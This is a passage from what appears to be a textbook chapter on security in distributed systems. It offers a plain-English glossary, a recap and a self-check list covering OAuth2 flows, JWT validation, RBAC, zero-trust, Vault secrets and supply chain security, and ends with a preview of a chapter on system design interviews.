**OAuth2 and OIDC** — The standards for getting tokens: *Authorization Code + PKCE* (users), *Client Credentials* (service-to-service), *Device Flow* (limited-input gadgets). OIDC adds user identity (the ID token). *(explained fully in "Learning Objectives" and "1. OAuth2 Flows: Choosing the Right One" above)*

**JWT five checks** — Algorithm, signature, expiry, audience, issuer; each blocks a specific attack class. *(explained fully in "The Five Critical JWT Validation Steps" above)*

**RBAC with cached permission sets and invalidation** — Roles contain permissions; users have roles; a user's set is cached for speed and deleted when roles change. **OPA** — a policy engine that decouples rules from code, supporting *policy-as-code*: version control, testing, consistent enforcement. *(explained fully in "3. Role-Based Access Control (RBAC) at Scale" and "4. Open Policy Agent (OPA): Decoupled Policy Enforcement" above)*

**Identity-based trust (mTLS, SPIFFE/SPIRE)** — Services prove who they are with certificates; authorization policy limits what each identity can do; *network policies* stop *lateral movement* (attackers hopping between machines). *(explained fully in "Implementing Zero-Trust in Microservices" above)*

**Secrets management and dynamic credentials** — Vault or AWS Secrets Manager remove static credentials; dynamic ones expire automatically, limiting *blast radius*. *(explained fully in "6. Secrets Management with HashiCorp Vault" above)*

**Supply chain security (SLSA, SBOM, Sigstore)** — Make sure the software you deploy is the software you built. SolarWinds and Log4Shell showed that build pipelines and dependencies are major attack routes. *(explained fully in "7. Supply Chain Security: SLSA, SBOM, and Sigstore" above)*

**Sophisticated adversaries / dominant attack vector** — Skilled, well-resourced attackers; the most common route used.

</details>

Security in distributed systems rests on three pillars: authentication (proving identity), authorization (enforcing access policy), and transport security (protecting data in transit). Zero-trust extends these three pillars by requiring they be applied to every request, from every source, regardless of network location.

OAuth2 and OIDC provide the industry standard for authentication flows: Authorization Code + PKCE for user-facing applications, Client Credentials for service-to-service authentication, and Device Flow for input-constrained devices. JWTs are the mechanism for conveying identity between services — but only when validated correctly: algorithm restriction, signature verification, expiration, audience, and issuer checks are all required and each prevents a specific attack class.

RBAC is the practical authorization model for most systems: roles with permissions, users with roles, cached permission sets for performance, and explicit cache invalidation on role change. OPA (Open Policy Agent) decouples complex authorization policy from application code, enabling policy-as-code with version control, testing, and consistent enforcement across all services.

Zero-trust replaces perimeter trust with identity-based trust: every service proves its identity via mTLS (SPIFFE/SPIRE certificates), authorization policies enforce what each service identity may do, and network policies prevent lateral movement after compromise. Secrets management via Vault or AWS Secrets Manager eliminates static credentials — dynamic credentials expire automatically, limiting the blast radius of any compromise.

Supply chain security (SLSA, SBOM, Sigstore) ensures the software you deploy is the software you built — not a tampered artifact. The SolarWinds and Log4Shell incidents demonstrated that build pipeline compromise and dependency vulnerabilities are the dominant attack vectors for sophisticated adversaries.

---

## What You Should Now Be Able To Explain

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Self-check list** — A list of skills to test yourself against. If you cannot explain an item out loud, revisit the section named.

**OAuth2 flow selection (implicit vs PKCE)** — Why Authorization Code + PKCE is used instead of the *implicit flow* (an old recipe that returned tokens directly through the browser's address bar, where they could leak and be stolen; now discouraged). *(explained fully in "1. OAuth2 Flows: Choosing the Right One" above)*

**JWT validation completeness** — The five checks and which attack each stops. *(explained fully in "The Five Critical JWT Validation Steps" above)*

**RBAC at scale: users→roles→permissions** — The arrows (`→`) mean "have": users have roles, roles have permissions. The Redis per-user permission set is *cached* and explicitly *invalidated*; permissions embedded in a JWT cannot support *real-time revocation* (cancel at once). *(explained fully in "RBAC Data Model" and "Caching RBAC Decisions" above)*

**Zero-trust principles** — Three pillars: identity via mTLS, authorization via policy, context evaluation via anomaly detection; implemented with Kubernetes *NetworkPolicy* plus Istio *AuthorizationPolicy*. *(explained fully in "Zero-Trust Principles (Google BeyondCorp Model)" and "Implementing Zero-Trust in Microservices" above)*

**Dynamic credentials and secret zero** — Static passwords are a standing liability; Vault generates per-instance, TTL-limited credentials; Kubernetes auth solves the bootstrapping problem. *(explained fully in "The Secret Zero Problem" and "Dynamic Secrets: Database Credentials" above)*

**Supply chain security** — An SBOM's value during Log4Shell; Sigstore *keyless signing* ties image provenance to CI/CD identity; each SLSA level defends against a particular attack class. *(explained fully in "7. Supply Chain Security: SLSA, SBOM, and Sigstore" above)*

**Mechanism vs memorisation** — The list asks you to explain *why*, not recite.

</details>

- **OAuth2 flow selection:** Why Authorization Code + PKCE (not implicit) for browsers and mobile, Client Credentials for service-to-service, Device Flow for constrained devices — and what security property each design decision provides
- **JWT validation completeness:** The five required validation steps (algorithm, signature, expiry, audience, issuer), the specific attack prevented by each, and why skipping any single step introduces a vulnerability class
- **RBAC at scale:** The data model (users→roles→permissions), the caching layer (Redis per-user permission set with explicit invalidation), and why JWT-embedded roles are insufficient for systems that need real-time revocation
- **Zero-trust principles:** Why perimeter security fails for cloud-native architectures, the three technical pillars (identity via mTLS, authorization via policy, context evaluation via anomaly detection), and how Kubernetes NetworkPolicy + Istio AuthorizationPolicy implement the model
- **Dynamic credentials:** Why static database passwords are a standing security liability, how Vault generates per-instance, TTL-limited credentials, and how the Kubernetes auth method solves the secret-zero bootstrapping problem
- **Supply chain security:** What an SBOM is and why it was operationally critical during Log4Shell, how Sigstore keyless signing ties container image provenance to CI/CD identity, and what SLSA level protects against which attack class

---

## What To Learn Next

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Chapter 34 — System Design Interview Mastery** — The next chapter, about the *system design interview*: a hiring interview where you design a large software system (like a URL shortener) on a whiteboard while explaining your reasoning. **Staff and Principal Engineer roles** are senior positions for which this interview is the main test; **L5/L6/L7** are common level numbers at large tech companies for Senior, Staff and Principal engineers. **Top-tier companies** means the most selective employers.

**Framework (requirements → estimation → high-level design → deep dive → bottlenecks → trade-offs)** — A repeatable order of work: *requirements clarification* (ask what exactly must be built), *estimation* (rough maths on traffic and storage), *high-level design* (boxes and arrows), *deep dive* (detail on the hard parts), *bottlenecks* (the slowest or most overloaded parts), *trade-offs* (choices and their costs).

**The ten canonical problems** — Classic design tasks: *URL shortener* (turn long web addresses into short ones), *rate limiter* (cap how many requests a user may make), *distributed cache* (a fast shared memory across many machines), *notification system*, *feed ranking* (ordering a social media feed), *ride-sharing*, *payment system*, *search autocomplete*, *video streaming platform*, *distributed file storage*.

**Back-of-envelope estimation (QPS, storage, bandwidth)** — Quick rough arithmetic to judge scale. *QPS* is queries per second (like RPS); *storage* is how much data must be kept; *bandwidth* is how much data moves per second.

**Failure modes in interviews** — *Over-engineering* (building too much), *under-specifying* (too vague), *jumping to a solution* before understanding the requirements.

**Operational considerations / evolution path / cost analysis** — Principal-level thinking: how the system will be run, how it will change over time, and what it will cost. **Senior-level thinking** is choosing correct components and reasonable options.

**Synthesise / systematic** — To combine many ideas into one organised approach.

**Distributed systems fundamentals** — The core ideas of building systems from many cooperating computers, which the chapters so far have taught.

</details>

**Chapter 34 — System Design Interview Mastery: Framework, Patterns, and Execution**

Having built comprehensive knowledge of distributed systems fundamentals through Chapter 33, Chapter 34 synthesizes everything into a systematic framework for the system design interview — the primary evaluation mechanism for Staff and Principal Engineer roles at top-tier companies. We will examine the exact structure interviewers expect (requirements clarification → estimation → high-level design → deep dive → bottlenecks → trade-offs), the ten canonical system design problems (URL shortener, rate limiter, distributed cache, notification system, feed ranking, ride-sharing, payment system, search autocomplete, video streaming platform, distributed file storage) with complete walkthrough answers, the specific signals interviewers look for at each level (L5/Senior vs L6/Staff vs L7/Principal), and common failure modes that cause rejection (over-engineering, under-specifying, jumping to solution before understanding requirements). We will cover back-of-envelope estimation rigorously (QPS, storage, bandwidth calculations), the art of making and justifying trade-offs under time pressure, and how to demonstrate Principal-level thinking (failure modes, operational considerations, evolution path, cost analysis) versus Senior-level thinking (correct components, reasonable choices).
